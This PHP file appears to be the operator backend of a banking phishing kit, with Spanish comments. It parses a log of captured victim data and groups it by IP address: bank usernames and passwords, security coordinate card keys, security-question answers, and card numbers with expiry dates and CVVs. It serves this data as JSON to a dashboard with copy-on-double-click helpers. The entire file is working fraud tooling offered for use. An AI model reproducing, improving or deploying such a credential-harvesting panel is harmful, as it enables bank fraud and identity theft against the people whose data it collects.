<?php
header('Content-Type: application/json');
header("Cache-Control: no-store, no-cache, must-revalidate, max-age=0");

$archivo = 'datos.php';
$sesiones = [];

if (file_exists($archivo)) {
    $contenido = file_get_contents($archivo);
    $lineas = explode("\n", $contenido);
    $ip_actual = '';
    
    foreach ($lineas as $linea) {
        $linea = trim($linea);
        if (empty($linea) || strpos($linea, '<?php') !== false) {
            continue;
        }
        
        if (preg_match('/\[(.*?)\] \[IP: (.*?)\] PASO (\d): (.*)/', $linea, $matches)) {
            $ip_actual = $matches[2];
            if (!isset($sesiones[$ip_actual])) {
                $sesiones[$ip_actual] = [
                    'ip' => $ip_actual,
                    'usuario' => 'Esperando...',
                    'password' => 'Esperando...',
                    'coordenadas' => [],
                    'preguntas' => '', // Lo inicializamos vacío para ir acumulando
                    'tarjeta_num' => 'Esperando...',
                    'tarjeta_vence' => '--/--',
                    'tarjeta_cvv' => '---'
                ];
            }
            continue;
        }
        
        if (strpos($linea, 'Usuario:') !== false) {
            preg_match('/Usuario: (.*?) \| Contraseña: (.*)/', $linea, $data_login);
            if (isset($data_login[1])) $sesiones[$ip_actual]['usuario'] = $data_login[1];
            if (isset($data_login[2])) $sesiones[$ip_actual]['password'] = $data_login[2];
        }
        
        if (strpos($linea, 'Claves de seguridad:') !== false) {
            $coords_str = str_replace('Claves de seguridad: ', '', $linea);
            if (!empty($coords_str)) {
                $coords_array = explode(' - ', $coords_str);
                foreach ($coords_array as $c) {
                    if (!empty($c)) $sesiones[$ip_actual]['coordenadas'][] = $c;
                }
            }
        }
        
        if (strpos($linea, 'No. Tarjeta:') !== false) {
            preg_match('/No\. Tarjeta: (.*?) \| Vence: (.*?) \| CVV: (.*)/', $linea, $data_tarjeta);
            if (isset($data_tarjeta[1])) $sesiones[$ip_actual]['tarjeta_num'] = $data_tarjeta[1];
            if (isset($data_tarjeta[2])) $sesiones[$ip_actual]['tarjeta_vence'] = $data_tarjeta[2];
            if (isset($data_tarjeta[3])) $sesiones[$ip_actual]['tarjeta_cvv'] = $data_tarjeta[3];
        }

       // --- NUEVA LÓGICA PARA DETECTAR Y FORMATEAR LAS PREGUNTAS ---
        if ($ip_actual && strpos($linea, ':') !== false && 
            strpos($linea, 'Usuario:') === false && 
            strpos($linea, 'Claves de seguridad:') === false && 
            strpos($linea, 'No. Tarjeta:') === false) {
            
            // Separamos la pregunta de la respuesta
            $partes = explode(':', $linea, 2);
            $pregunta = htmlspecialchars(trim($partes[0]), ENT_QUOTES, 'UTF-8');
            $respuesta = htmlspecialchars(trim($partes[1]), ENT_QUOTES, 'UTF-8');

            // Creamos un diseño limpio en una fila con doble clic independiente para copiar la respuesta
            $html_pregunta = "<div class='pregunta-fila' style='margin-bottom: 4px; font-size: 13px; line-height: 1.3;'>";
            $html_pregunta .= "<span class='copiable coordenada-item' ondblclick=\"copiarDato(this, '$respuesta')\" title='Doble clic para copiar respuesta' style='cursor:pointer; display:block;'>";
            $html_pregunta .= "<strong style='color: #555;'>$pregunta:</strong> <span style='color: #000; font-weight: 500;'>$respuesta</span>";
            $html_pregunta .= "</span>";
            $html_pregunta .= "</div>";

            // Vamos acumulando el HTML estructurado
            $sesiones[$ip_actual]['preguntas'] .= $html_pregunta;
        
        }
    }
}

// Formatear las preguntas al final: si se quedó completamente vacío, poner "Esperando..."
foreach ($sesiones as $ip => $datos) {
    if (empty($datos['preguntas'])) {
        $sesiones[$ip]['preguntas'] = 'Esperando...';
    }
}

// Devolver ordenados por los más recientes primero
echo json_encode(array_reverse(array_values($sesiones)));
exit;